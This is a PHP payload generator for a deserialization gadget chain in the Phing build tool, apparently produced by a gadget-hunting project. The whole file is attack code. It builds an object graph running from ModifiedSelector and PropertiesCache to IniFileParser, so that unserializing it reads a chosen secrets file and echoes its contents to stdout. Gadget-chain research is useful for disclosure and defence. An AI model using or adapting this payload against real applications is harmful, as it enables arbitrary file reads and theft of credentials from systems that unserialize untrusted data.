<?php
/**
 * PHP deserialization-chain payload generator
 * project: phing  chain: fr-e
 * chain: same → outer `ModifiedSelector::configure` → `strpos(Parameter name = PropertiesCache)` → `PropertiesCache::__toString` → `load` → `IniFileParser → IniFileParser.php:38` `file()
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fr-e.php > payload.ser
 */

namespace Phing\Task\Ext {
#[\AllowDynamicProperties]
class WikiPublishTask {
    public $project;
    public $location;
    public $description;
    public $target;
    public $taskType;
    public $taskName;
    public $wrapper;
    public $invalid;
    public $replacement;
    public $apiUrl;
    public $apiUser;
    public $apiPassword;
    public $id;
    public $title;
    public $content;
    public $mode;
    public $modeMap;
    public $curl;
    public $apiEditToken;
    public $cookiesFile;
}
}

namespace Phing\Type\Selector {
#[\AllowDynamicProperties]
class ModifiedSelector {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $errmsg;
    public $cause;
    public $parameters;
    public $cacheName;
    public $cacheClass;
    public $algoName;
    public $algorithmClass;
    public $compName;
    public $comparatorClass;
    public $update;
    public $selectDirectories;
    public $cache;
    public $algorithm;
    public $comparator;
    public $delayUpdate;
    public $modified;
    public $isConfigured;
    public $cachefile;
    public $configParameter;
    public $specialParameter;
}
}

namespace Phing\Type {
#[\AllowDynamicProperties]
class Parameter {
    public $project;
    public $location;
    public $description;
    public $checked;
    public $ref;
    public $name;
    public $type;
    public $value;
    public $parameters;
}
}

namespace Phing\Type\Selector\Modified {
#[\AllowDynamicProperties]
class PropertiesCache {
    public $cachefile;
    public $cache;
    public $cacheLoaded;
    public $cacheDirty;
}
}

namespace Phing\Io {
#[\AllowDynamicProperties]
class File {
    public $path;
    public $prefixLength;
}

#[\AllowDynamicProperties]
class IniFileParser {
}
}

namespace Phing\Util {
#[\AllowDynamicProperties]
class Properties {
    public $properties;
    public $fileParser;
    public $file;
}

#[\AllowDynamicProperties]
class DataStore {
    public $data;
    public $file;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v2 = (new \ReflectionClass('Phing\\Task\\Ext\\WikiPublishTask'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00target", "\x00*\x00taskType", "\x00*\x00taskName", "\x00*\x00wrapper", "\x00Phing\\Task\x00invalid", "\x00Phing\\Task\x00replacement", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUrl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiUser", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiPassword", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00id", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00title", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00content", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00mode", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00modeMap", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00curl", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00apiEditToken", "\x00Phing\\Task\\Ext\\WikiPublishTask\x00cookiesFile"];
setp($v2, "project", null);
setp($v2, "location", null);
setp($v2, "description", null);
setp($v2, "target", null);
setp($v2, "taskType", null);
setp($v2, "taskName", null);
setp($v2, "wrapper", null);
setp($v2, "invalid", null);
setp($v2, "replacement", null);
setp($v2, "apiUrl", null);
setp($v2, "apiUser", null);
setp($v2, "apiPassword", null);
setp($v2, "id", null);
setp($v2, "title", null);
setp($v2, "content", null);
setp($v2, "mode", "append");
setp($v2, "modeMap", ["overwrite" => "text", "append" => "appendtext", "prepend" => "prependtext"]);
setp($v2, "curl", null);
setp($v2, "apiEditToken", null);
$v25 = (new \ReflectionClass('Phing\\Type\\Selector\\ModifiedSelector'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00Phing\\Type\\Selector\\BaseSelector\x00errmsg", "\x00Phing\\Type\\Selector\\BaseSelector\x00cause", "\x00*\x00parameters", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cacheClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algoName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithmClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00compName", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparatorClass", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00update", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00selectDirectories", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cache", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00algorithm", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00comparator", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00delayUpdate", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00modified", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00isConfigured", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00cachefile", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00configParameter", "\x00Phing\\Type\\Selector\\ModifiedSelector\x00specialParameter"];
setp($v25, "project", null);
setp($v25, "location", null);
setp($v25, "description", null);
setp($v25, "checked", true);
setp($v25, "ref", null);
setp($v25, "errmsg", null);
setp($v25, "cause", null);
setp($v25, "parameters", null);
setp($v25, "cacheName", null);
setp($v25, "cacheClass", null);
setp($v25, "algoName", null);
setp($v25, "algorithmClass", null);
setp($v25, "compName", null);
setp($v25, "comparatorClass", null);
setp($v25, "update", true);
setp($v25, "selectDirectories", true);
setp($v25, "cache", null);
setp($v25, "algorithm", null);
setp($v25, "comparator", null);
setp($v25, "delayUpdate", true);
setp($v25, "modified", 0);
setp($v25, "isConfigured", false);
setp($v25, "cachefile", null);
$v50 = (new \ReflectionClass('Phing\\Type\\Parameter'))->newInstanceWithoutConstructor();
$v50->__props = ["\x00*\x00project", "\x00Phing\\ProjectComponent\x00location", "\x00Phing\\ProjectComponent\x00description", "\x00*\x00checked", "\x00Phing\\Type\\DataType\x00ref", "\x00*\x00name", "\x00*\x00type", "\x00*\x00value", "\x00*\x00parameters"];
setp($v50, "project", null);
setp($v50, "location", null);
setp($v50, "description", null);
setp($v50, "checked", true);
setp($v50, "ref", null);
$v56 = (new \ReflectionClass('Phing\\Type\\Selector\\Modified\\PropertiesCache'))->newInstanceWithoutConstructor();
$v56->__props = ["\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cachefile", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cache", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cacheLoaded", "\x00Phing\\Type\\Selector\\Modified\\PropertiesCache\x00cacheDirty"];
$v57 = (new \ReflectionClass('Phing\\Io\\File'))->newInstanceWithoutConstructor();
$v57->__props = ["\x00Phing\\Io\\File\x00path", "\x00Phing\\Io\\File\x00prefixLength"];
setp($v57, "path", "/data/phpggc-hunt/projects/phing/expand/proof/fre-secret.ini");
setp($v57, "prefixLength", 1);
setp($v56, "cachefile", $v57);
$v60 = (new \ReflectionClass('Phing\\Util\\Properties'))->newInstanceWithoutConstructor();
$v60->__props = ["\x00Phing\\Util\\Properties\x00properties", "\x00Phing\\Util\\Properties\x00fileParser", "\x00Phing\\Util\\Properties\x00file"];
setp($v60, "properties", []);
$v62 = (new \ReflectionClass('Phing\\Io\\IniFileParser'))->newInstanceWithoutConstructor();
$v62->__props = [];
setp($v60, "fileParser", $v62);
setp($v60, "file", null);
setp($v56, "cache", $v60);
setp($v56, "cacheLoaded", false);
setp($v56, "cacheDirty", true);
setp($v50, "name", $v56);
setp($v50, "type", null);
setp($v50, "value", "x");
setp($v50, "parameters", []);
setp($v25, "configParameter", [0 => $v50]);
setp($v25, "specialParameter", []);
setp($v2, "cookiesFile", $v25);
$v70 = (new \ReflectionClass('Phing\\Util\\DataStore'))->newInstanceWithoutConstructor();
$v70->__props = ["\x00Phing\\Util\\DataStore\x00data", "\x00Phing\\Util\\DataStore\x00file"];
setp($v70, "data", $v56);
$v72 = (new \ReflectionClass('Phing\\Io\\File'))->newInstanceWithoutConstructor();
$v72->__props = ["\x00Phing\\Io\\File\x00path", "\x00Phing\\Io\\File\x00prefixLength"];
setp($v72, "path", "php://stdout");
setp($v72, "prefixLength", 1);
setp($v70, "file", $v72);
$payload = [0 => $v2, 1 => $v70];

echo hunt_ws($payload);
}
